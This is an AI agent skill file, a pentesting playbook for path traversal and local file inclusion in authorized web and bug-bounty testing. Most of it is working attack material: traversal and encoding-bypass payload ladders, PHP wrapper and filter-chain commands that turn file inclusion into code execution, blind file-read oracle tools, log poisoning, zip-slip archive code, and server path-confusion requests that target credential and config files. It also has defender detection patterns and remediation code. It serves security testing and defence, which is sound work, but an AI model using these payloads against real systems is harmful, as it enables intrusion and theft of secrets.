---
name: godmode-path-traversal
description: "Path traversal and local file inclusion (LFI) for authorized web and bug bounty testing: ../ traversal in download, template, language and image parameters; encoding and normalization bypass ladders (double encoding, overlong UTF-8, non-recursive strip, ..;/ on Tomcat); Windows path forms and WorstFit Best-Fit characters; PHP wrappers (php://filter, data://, phar://, zip://), filter chains for LFI to RCE and blind file read (php_filter_chain_generator, error oracle, lightyear, wrapwrap, CNEXT CVE-2024-2961), log poisoning; zip slip and symlink entries (CVE-2025-3445); server path confusion (Apache Confusion Attacks, nginx alias off-by-slash, Spring CVE-2024-38819). Tools ffuf, DotDotPwn, Burp. Load when a parameter, path segment or archive entry names a server file. Do not use for client-side path traversal (use godmode-cspt) or upload validation itself (use godmode-file-upload)."
version: "1.0.0"
last_verified: "2026-12-31"
category: web
surface: "Web application / file read, include and extraction paths"
severity: high
difficulty: intermediate
triggers:
  - "path traversal"
  - "directory traversal"
  - "lfi"
  - "local file inclusion"
  - "php filter chain"
  - "zip slip"
  - "../ bypass"
  - "file read vulnerability"
  - "apache confusion attack"
  - "nginx alias traversal"
  - "worstfit"
tags:
  - path-traversal
  - lfi
  - file-read
  - web
  - bug-bounty
mitre:
  - T1190
  - T1083
cwe:
  - CWE-22
  - CWE-23
  - CWE-36
  - CWE-73
  - CWE-98
  - CWE-59
owasp:
  - "A01:2021"
  - "A01:2025"
  - "WSTG-ATHZ-01"
  - "WSTG-INPV-11"
capec:
  - CAPEC-126
  - CAPEC-252
tools:
  - ffuf
  - dotdotpwn
  - burp-suite
  - php_filter_chain_generator
  - php_filter_chains_oracle_exploit
  - lightyear
  - wrapwrap
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-file-upload
  - godmode-rce
  - godmode-ssrf
  - godmode-waf-bypass
  - godmode-access-control
  - godmode-deserialization
  - godmode-info-disclosure
  - godmode-cspt
  - godmode-web-cache-poisoning
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — Path traversal"
    url: "https://portswigger.net/web-security/file-path-traversal"
    kind: docs
  - title: "Orange Tsai — Confusion Attacks: Exploiting Hidden Semantic Ambiguity in Apache HTTP Server"
    url: "https://blog.orange.tw/posts/2024-08-confusion-attacks-en/"
    date: "2024-08"
    kind: research
  - title: "Orange Tsai and splitline — WorstFit: Unveiling Hidden Transformers in Windows ANSI"
    url: "https://blog.orange.tw/posts/2025-01-worstfit-unveiling-hidden-transformers-in-windows-ansi/"
    date: "2025-01-09"
    kind: research
  - title: "PortSwigger Research — Top 10 web hacking techniques of 2024"
    url: "https://portswigger.net/research/top-10-web-hacking-techniques-of-2024"
    date: "2025-02-04"
    kind: research
  - title: "Synacktiv — PHP filters chain: what is it and how to use it (Rémi Matasse)"
    url: "https://www.synacktiv.com/publications/php-filters-chain-what-is-it-and-how-to-use-it"
    date: "2022-10-18"
    kind: research
  - title: "Synacktiv — PHP filter chains: file read from error-based oracle (Rémi Matasse)"
    url: "https://www.synacktiv.com/publications/php-filter-chains-file-read-from-error-based-oracle"
    date: "2023-03-21"
    kind: research
  - title: "synacktiv/php_filter_chain_generator — README"
    url: "https://github.com/synacktiv/php_filter_chain_generator"
    kind: tool
  - title: "synacktiv/php_filter_chains_oracle_exploit — README"
    url: "https://github.com/synacktiv/php_filter_chains_oracle_exploit"
    kind: tool
  - title: "Lexfo — Iconv, set the charset to RCE: exploiting the glibc to hack the PHP engine, part 1 (Charles Fol, CVE-2024-2961)"
    url: "https://blog.lexfo.fr/iconv-cve-2024-2961-p1.html"
    date: "2024-05-27"
    kind: research
  - title: "Lexfo — Lightyear: dumping files in blind conditions with PHP filters (Charles Fol)"
    url: "https://blog.lexfo.fr/lightyear-file-dump.html"
    date: "2024-11-04"
    kind: research
  - title: "ambionics/wrapwrap — add a prefix and suffix to file contents with php://filter"
    url: "https://github.com/ambionics/wrapwrap"
    kind: tool
  - title: "CVE-2025-3445 — mholt/archiver zip slip via symlinks (CVE record)"
    url: "https://www.cve.org/CVERecord?id=CVE-2025-3445"
    date: "2025-04-13"
    kind: cve
  - title: "CVE-2024-38819 — Spring Framework functional web frameworks path traversal (Spring advisory)"
    url: "https://spring.io/security/cve-2024-38819"
    date: "2024-12-19"
    kind: advisory
  - title: "CVE-2024-4577 — PHP-CGI argument injection via Windows Best-Fit (PHP advisory)"
    url: "https://github.com/php/php-src/security/advisories/GHSA-3qgc-jrrr-25jv"
    date: "2024-06-09"
    kind: advisory
  - title: "Apache HTTP Server 2.4 vulnerabilities (CVE-2024-38474, CVE-2024-38475, CVE-2024-38476 fixed in 2.4.60)"
    url: "https://httpd.apache.org/security/vulnerabilities_24.html"
    date: "2024-07-01"
    kind: advisory
  - title: "Detectify — Common Nginx misconfigurations that leave your web server open to attack"
    url: "https://blog.detectify.com/2020/11/10/common-nginx-misconfigurations/"
    date: "2020-11-10"
    kind: blog
  - title: "Orange Tsai — Breaking Parser Logic: Take Your Path Normalization Off and Pop 0days Out (Black Hat USA 2018)"
    url: "https://i.blackhat.com/us-18/Wed-August-8/us-18-Orange-Tsai-Breaking-Parser-Logic-Take-Your-Path-Normalization-Off-And-Pop-0days-Out-2.pdf"
    date: "2018-08-08"
    kind: talk
  - title: "DotDotPwn (wireghoul) — directory traversal fuzzer"
    url: "https://github.com/wireghoul/dotdotpwn"
    kind: tool
  - title: "OWASP WSTG v4.2 — Testing Directory Traversal File Include; Testing for Local File Inclusion"
    url: "https://wstg.owasp.org/v4.2/4-Web_Application_Security_Testing/"
    kind: standard
---

# Path Traversal and Local File Inclusion

A path traversal exists when input reaches a file system API (open, include, send, extract) and can name a file outside the intended directory. The impact ladder runs from reading `/etc/hostname`, through source code and secrets, to code execution when the sink is a PHP `include`, when a written file lands in a web root or cron path, or when the read file is a credential. Modern bugs are less about `../` and more about **disagreement**: a proxy and a backend normalize a path differently, a Windows API rewrites a Unicode character into `\`, an archive library follows a symlink entry.

> **Authorization:** Only run these techniques against systems within a written, authorized scope (signed engagement, bug-bounty program policy, your own lab, or a CTF). Confirm scope and rules of engagement before acting. See `godmode-rules-of-engagement`. Prove reads with benign files (`/etc/hostname`, `C:\Windows\win.ini`); never overwrite files on a production host, and use canary filenames for any write test.

## Quick Workflow

1. **Find sinks:** parameters and path segments that look like files (`file=`, `path=`, `template=`, `lang=`, `page=`, `doc=`, `img=`, `download/<name>`), exports, PDF/image generators, archive uploads.
2. **Baseline:** request a legitimate file; note size, content type and error for a missing file.
3. **Probe:** `../` depth ladder to a benign file, then absolute paths, then the bypass ladder ([bypasses.md](bypasses.md)).
4. **Classify the sink:** read (`readfile`, `sendFile`), include (`include`, template loader), write (extract, upload, save), or existence check (`file_exists`, which wrappers do not reach).
5. **Escalate:** read source and config; PHP include to RCE via filter chains; blind read via error oracle; writes to web root.
6. **Check the stack's path confusion:** proxy vs backend rules (Apache, nginx, Tomcat, Spring), Windows Best-Fit.
7. **Prove** with a benign file and stop.

---

## Reconnaissance & Surface Mapping

```bash
# parameters whose names or values look like files
grep -Eio '[?&](file|path|filename|page|template|tpl|lang|locale|doc|document|folder|dir|img|image|load|read|include|view|download|export|style|theme|module)=[^&]*' urls.txt | sort -u
# path-segment downloads
grep -Ei '/(download|files?|static|assets|attachments?|export|media)/' urls.txt | sort -u
# server stack hints for path confusion
curl -sI https://target.example | grep -Ei '^(server|x-powered-by|via):'
```

Also map: image resizers (`/resize?src=`), PDF and report renderers that load templates, i18n loaders (`?lang=en` mapping to `en.json` or `en.php`), log viewers in admin panels, backup/restore features, and any upload that accepts zip, tar, jar, docx, xlsx or apk.

---

## Detection & Triage

```text
?file=../../../../../../etc/hostname          Linux benign target
?file=..\..\..\..\..\..\windows\win.ini       Windows benign target
?file=/etc/hostname                            absolute path accepted?
?file=....//....//....//etc/hostname           non-recursive strip
?file=..%252f..%252f..%252fetc%252fhostname    double encoding
?file=/var/www/images/../../../etc/hostname    required prefix
?file=../../../etc/hostname%00.png             required suffix (legacy null byte)
```

Interpretation:

- Content of the target file: confirmed read. Count the depth that works; it reveals the base directory.
- Different error for "exists but forbidden" vs "does not exist": an existence oracle even without read.
- PHP warning text such as `include(...): Failed to open stream` names the include sink and the base path: test wrappers.
- Response time grows with path depth or wrapper use: blind sink; go to the error or timing oracle.
- No change at any depth: try other parameters, the segment form (`/download/..%2f..%2fetc%2fhostname`) and the server path confusion section.

DotDotPwn and ffuf automate the ladder:

```bash
perl dotdotpwn.pl -m http-url -u 'https://target.example/view?file=TRAVERSAL' -k 'root:' -f /etc/passwd -d 8 -t 300 -b
ffuf -u 'https://target.example/view?file=FUZZ' -w traversal-ladder.txt -mr 'root:x:0:0|\[fonts\]' -t 10
```

(`-k` is the match pattern, `-d` depth, `-t` delay in ms, `-b` break on first hit.)

---

## Exploitation

### Read high-value files

Linux: `/etc/passwd`, `/proc/self/environ`, `/proc/self/cmdline`, `/proc/self/cwd/<app file>`, application config (`.env`, `config/database.yml`, `application.properties`, `settings.py`, `wp-config.php`), cloud and SSH credentials of the service user. Windows: `C:\Windows\win.ini`, `C:\inetpub\wwwroot\web.config`, `C:\Windows\System32\inetsrv\config\applicationHost.config`. Full list in [arsenal.md](arsenal.md) §3. `/proc/self/cwd/` reaches the app's working directory without knowing its absolute path.

### PHP wrappers

```text
php://filter/convert.base64-encode/resource=index.php      source of a PHP file instead of executing it
php://filter/read=string.rot13/resource=index.php           alternative filter if base64 is blocked
data://text/plain;base64,PD9waHAgZWNobyAnZ20nOyA/Pg==       include runs it only with allow_url_include=On
zip://uploads/avatar.jpg%23shell.php                        include a file inside an uploaded zip
phar://uploads/avatar.jpg/x                                 phar metadata deserialization (PHP < 8.0 for most sinks) -> godmode-deserialization
expect://id                                                 only if the expect extension is loaded (rare)
```

### PHP filter chains: LFI to RCE without a file write

Synacktiv (2022-10-18) showed that a chain of `convert.iconv.*` filters applied to `php://temp` can generate arbitrary bytes, so any `include`/`require` with a controlled full path executes attacker PHP without uploading anything. Needs iconv support; chains are long (about 14 KB for their Laravel example), so Apache's 8 KB header-line limit can block GET-based delivery.

```bash
python3 php_filter_chain_generator.py --chain '<?php echo 7*7; ?>  '
# output: one php://filter/convert.iconv...|... chain ending in /resource=php://temp
curl -s "https://target.example/index.php?page=$(cat chain.txt)"    # 49 in the response proves execution
```

### Blind file read through non-include sinks

When the sink only reads (`file_get_contents`, `getimagesize`, `md5_file`, `hash_file`, `readfile`, `finfo->file`, `parse_ini_file`, `copy`) and nothing is reflected, use the error-based oracle (Synacktiv, 2023-03-21): an iconv chain inflates the data until the memory limit is hit only when the first character is not hex, so error vs no error leaks the file one character at a time. `file_exists` and `is_file` are not affected (they call `stat()`).

```bash
python3 filters_chain_oracle_exploit.py --target https://target.example/api/check --file '/etc/hostname' --parameter url --verb POST
# add --time_based_attack when errors are not visible (see the tool's README for its value syntax)
./lightyear.py -c /etc/hostname      # Lexfo 2024-11-04: about 6 requests per base64 digit; implement Remote.oracle() first
```

wrapwrap adds a chosen prefix and suffix to the file contents (for example to make a JSON or XML parser echo the file); CNEXT (CVE-2024-2961, glibc iconv ISO-2022-CN-EXT overflow, reported working on PHP 7.0.0 to 8.3.7) turns some read primitives into RCE. Use CNEXT only where the program explicitly allows RCE proof, and prefer reporting the file read.

### Log, session and upload poisoning (include sinks)

Write PHP into a file the include can reach, then include it: web server access logs via `User-Agent`, `/proc/self/fd/N`, PHP session files (`/var/lib/php/sessions/sess_<PHPSESSID>`) when a session value is user-controlled, uploaded images with PHP in metadata. Use a harmless marker (`<?php echo 'gm-'.(7*7); ?>`). Log poisoning writes to shared logs: get explicit permission first.

### Archive extraction (zip slip and symlinks)

```python
# canary-only zip slip test archive; extraction should NOT create ../../gm_canary.txt
import zipfile
with zipfile.ZipFile("slip.zip", "w") as z:
    z.writestr("../../gm_canary.txt", "gm-canary")
    z.writestr("ok.txt", "ok")
```

Also test absolute names (`/tmp/gm_canary.txt`), Windows forms (`..\..\gm_canary.txt`) and symlink entries: an entry `link -> /tmp` followed by `link/gm_canary.txt`. mholt/archiver v3 (CVE-2025-3445, 3.0.0 to 3.5.1) wrote outside the target directory through symlink entries in ZIP files. Confirm the write only through a read-back of the canary via a separate read primitive or an application feature, never by overwriting something real.

### Server path confusion

- **Apache Confusion Attacks** (Orange Tsai, 2024-08; fixed in 2.4.60): `mod_rewrite` truncates the rewritten filename at an encoded `?`, so `/user/orange%2Fsecret.yml%3F` reads `secret.yml` past a `RewriteRule` suffix; `/admin.php%3Fooo.php` skipped a `<Files admin.php>` auth block under PHP-FPM; DocumentRoot confusion lets `/html/usr/share/...%3F` reach files outside the web root on Debian/Ubuntu layouts. CVE-2024-38474, CVE-2024-38475, CVE-2024-38476.
- **nginx alias off-by-slash:** `location /static { alias /usr/share/nginx/static/; }` (no trailing slash on the location) lets `/static../` resolve to `/usr/share/nginx/`. The same off-by-slash on `proxy_pass http://api/v1/;` turns `/api../server-status` into a request for the backend's `/server-status` (Detectify, 2020).
- **Tomcat behind a proxy:** `..;/` is a plain segment to most proxies and `..` to Tomcat: `/public/..;/manager/html`, `/app/..;/actuator/env`.
- **Spring Framework CVE-2024-38819:** static resources served through `WebMvc.fn`/`WebFlux.fn` were traversable (5.3.0 to 5.3.40, 6.0.0 to 6.0.24, 6.1.0 to 6.1.13).

### Windows: Best-Fit (WorstFit) and path forms

ANSI Windows APIs convert Unicode to the system code page with Best-Fit, so characters a filter never saw become separators (Orange Tsai and splitline, 2025-01-09):

| Character | Becomes | Code pages |
|---|---|---|
| U+00A5 `¥` | `\` | 932 (Japanese) |
| U+20A9 `₩` | `\` | 949 (Korean) |
| U+FF0F `／` | `/` | 874, 125x, 932, 949 |
| U+FF3C `＼` | `\` | 874, 125x, 932, 949 |
| U+00AD soft hyphen | `-` (argument injection) | 932, 936, 950 |

CVE-2024-4577 (PHP-CGI on Windows) is the argument-injection case (`?%ADs` style). For traversal, try `..／..／windows／win.ini` and `..¥..¥windows¥win.ini` against Windows targets. Other Windows forms: `..\`, `C:\`, `\\?\C:\`, UNC `\\<oast>\share\x` (also leaks NTLM, see `godmode-relay-poisoning`), 8.3 short names (`PROGRA~1`), trailing dots and spaces (`web.config.`), and `::$DATA` on NTFS.

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes |
|---|---|---|---|
| 2025-04-13 | CVE-2025-3445 zip slip via symlinks | mholt/archiver v3 (Go) | `archiver.Unarchive` of crafted ZIP writes outside the output dir |
| 2025-01-09 | WorstFit Best-Fit transformations | Windows apps using ANSI APIs | #4 of Top 10 of 2024; traversal and argument injection |
| 2024-12-19 | CVE-2024-38819 | Spring Framework functional endpoints | static resource traversal |
| 2024-11-04 | Lightyear blind file dump | PHP read sinks | faster error oracle than 2023 tooling |
| 2024-08 | Apache Confusion Attacks | Apache httpd < 2.4.60 | #1 of Top 10 of 2024 |
| 2024-06-09 | CVE-2024-4577 PHP-CGI | Windows CJK code pages | Best-Fit soft hyphen to `-` |
| 2024-05-27 | CNEXT CVE-2024-2961 | glibc iconv via php://filter | file read to RCE |
| 2023-03-21 | Error-based oracle file read | PHP read sinks | `php_filter_chains_oracle_exploit` |
| 2022-10-18 | PHP filter chains to RCE | PHP include sinks | `php_filter_chain_generator` |

---

## WAF / Filter / Defense Bypass

Full ladder in [bypasses.md](bypasses.md): encoding (single, double, overlong UTF-8, `%u` forms on IIS), stripping (`....//`, `..././`), mixed separators (`..\/`), prefix and suffix requirements, normalization order between proxy and app, Unicode and Best-Fit characters, and wrapper keyword filters (`PHP://FILTER`, `php://filter/read=` variants). Cross-check `godmode-waf-bypass` for generic WAF evasion.

---

## Proving Impact (Safe PoC)

- Read `/etc/hostname` or `C:\Windows\win.ini` and show the depth used; for source read, show the first lines of one non-secret file.
- If secrets are reachable (`.env`, `web.config`), show the key names with values redacted; do not use them.
- For include-to-RCE, `<?php echo 7*7; ?>` or `id` only, and only if the program allows RCE proof.
- For write primitives (zip slip), use `gm_canary.txt` in `/tmp` or the extraction parent; never overwrite existing files.
- Note the exact stack (proxy, server, framework, OS code page) that made the bypass work.

---

## Detection / Defender View

- Access logs: `../`, `..%2f`, `%252e`, `..;/`, `%c0%af`, `php://`, `data://`, `zip://`, `phar://`, fullwidth `／ ＼ ．` and `%A5`/`%AD` bytes in query strings and paths; very long query strings made of `convert.iconv` tokens (filter chains).
- PHP error logs: `failed to open stream`, `Allowed memory size exhausted` bursts from one client (error oracle), iconv conversion errors.
- File integrity monitoring on web roots and extraction directories; alerts on files created outside the intended extraction path.
- WAF rules on encoded traversal sequences catch the noisy probes; normalization differentials need config review (gixy for nginx, `RewriteRule` audit for Apache).

---

## Remediation

- Do not pass user input to file APIs. Map an identifier to a server-side path (`id -> /data/docs/<uuid>.pdf`).
- If a name must be accepted: canonicalize, then check containment, then open:

```python
from pathlib import Path
BASE = Path("/srv/app/files").resolve()
p = (BASE / user_name).resolve()
if not p.is_relative_to(BASE):      # Python 3.9+
    raise PermissionError("path escapes base")
```

```java
Path base = Paths.get("/srv/app/files").toRealPath();
Path p = base.resolve(userName).normalize().toRealPath();
if (!p.startsWith(base)) throw new SecurityException("path escapes base");
```

- PHP: never `include` a user-supplied path; use an allow-list of templates. Set `allow_url_include=Off`, restrict with `open_basedir`, and keep PHP and glibc patched (CVE-2024-2961).
- Archives: reject entries with absolute paths, `..`, or symlinks; resolve each entry against the destination and check containment before writing; the CVE-2025-3445 record lists no fixed v3 release, so migrate off mholt/archiver v3.
- Servers: Apache 2.4.60+ and review `RewriteRule` substitutions; nginx `location` and `alias` both with or both without trailing slashes; reject `;` path parameters at the proxy for Java backends; Spring Framework past the affected ranges of CVE-2024-38819 (6.1.14 or later on the open-source line).
- Windows: use wide-character APIs (`wmain`, `_wfopen`) or the UTF-8 code page; escaping alone does not stop Best-Fit.

---

## Engagement Cheatsheet

```bash
# 1. find candidates
grep -Eio '[?&](file|path|page|template|lang|doc|img|download|include)=[^&]*' urls.txt | sort -u
# 2. ladder to a benign file
ffuf -u 'https://t/view?file=FUZZ' -w traversal-ladder.txt -mr 'root:x:0:0|\[fonts\]' -t 10
perl dotdotpwn.pl -m http-url -u 'https://t/view?file=TRAVERSAL' -k 'root:' -f /etc/passwd -b
# 3. PHP include? read source, then filter chain proof
curl -s 'https://t/index.php?page=php://filter/convert.base64-encode/resource=index.php' | base64 -d | head
python3 php_filter_chain_generator.py --chain '<?php echo 7*7; ?>  '
# 4. blind read sink
python3 filters_chain_oracle_exploit.py --target https://t/api --file /etc/hostname --parameter url
# 5. path confusion
curl -s 'https://t/static../'  ;  curl -s 'https://t/app/..;/manager/html' -o /dev/null -w '%{http_code}\n'
# 6. archive upload: canary zip slip and symlink entries
```

---

## Pitfalls & OPSEC

- `/etc/passwd` is often blocked by WAF signatures; `/etc/hostname`, `/proc/self/cmdline` or the app's own files prove the same thing more quietly.
- Containers frequently lack the files you expect (`/var/log/apache2` points to stdout); read `/proc/self/environ` and app files instead.
- `realpath`-based fixes still fail if the check runs before a later decode; test double encoding against the real sink.
- Filter-chain payloads are huge: send them in POST bodies where possible and watch for 414/431 errors.
- Error-oracle and lightyear runs send thousands of requests and trigger memory errors on the target; agree the volume first.
- Zip slip tests against shared upload processors can overwrite other tenants' files if you guess a real name; use unique canary names only.
- Many programs treat reading public static files outside the intended folder as low impact; demonstrate a sensitive file or source code.

---

## Key References

- MITRE ATT&CK: T1190, T1083 · CWE-22, CWE-23, CWE-36, CWE-73, CWE-98, CWE-59 · OWASP A01:2021, A01:2025, WSTG-ATHZ-01, WSTG-INPV-11 · CAPEC-126, CAPEC-252
- PortSwigger Academy, Path traversal: https://portswigger.net/web-security/file-path-traversal
- Orange Tsai, Confusion Attacks (2024-08): https://blog.orange.tw/posts/2024-08-confusion-attacks-en/ · Apache advisories: https://httpd.apache.org/security/vulnerabilities_24.html
- Orange Tsai and splitline, WorstFit (2025-01-09): https://blog.orange.tw/posts/2025-01-worstfit-unveiling-hidden-transformers-in-windows-ansi/ · CVE-2024-4577: https://github.com/php/php-src/security/advisories/GHSA-3qgc-jrrr-25jv
- PortSwigger Top 10 of 2024: https://portswigger.net/research/top-10-web-hacking-techniques-of-2024
- Synacktiv filter chains (2022-10-18): https://www.synacktiv.com/publications/php-filters-chain-what-is-it-and-how-to-use-it · error oracle (2023-03-21): https://www.synacktiv.com/publications/php-filter-chains-file-read-from-error-based-oracle · tools: https://github.com/synacktiv/php_filter_chain_generator and https://github.com/synacktiv/php_filter_chains_oracle_exploit
- Lexfo CNEXT (2024-05-27): https://blog.lexfo.fr/iconv-cve-2024-2961-p1.html · Lightyear (2024-11-04): https://blog.lexfo.fr/lightyear-file-dump.html · wrapwrap: https://github.com/ambionics/wrapwrap
- CVE-2025-3445: https://www.cve.org/CVERecord?id=CVE-2025-3445 · CVE-2024-38819: https://spring.io/security/cve-2024-38819
- Detectify nginx misconfigurations (2020-11-10): https://blog.detectify.com/2020/11/10/common-nginx-misconfigurations/ · Orange Tsai, Breaking Parser Logic (BH USA 2018): https://i.blackhat.com/us-18/Wed-August-8/us-18-Orange-Tsai-Breaking-Parser-Logic-Take-Your-Path-Normalization-Off-And-Pop-0days-Out-2.pdf
- DotDotPwn: https://github.com/wireghoul/dotdotpwn · OWASP WSTG v4.2: https://wstg.owasp.org/v4.2/4-Web_Application_Security_Testing/
- Payload lists: [arsenal.md](arsenal.md) · bypass ladder: [bypasses.md](bypasses.md)
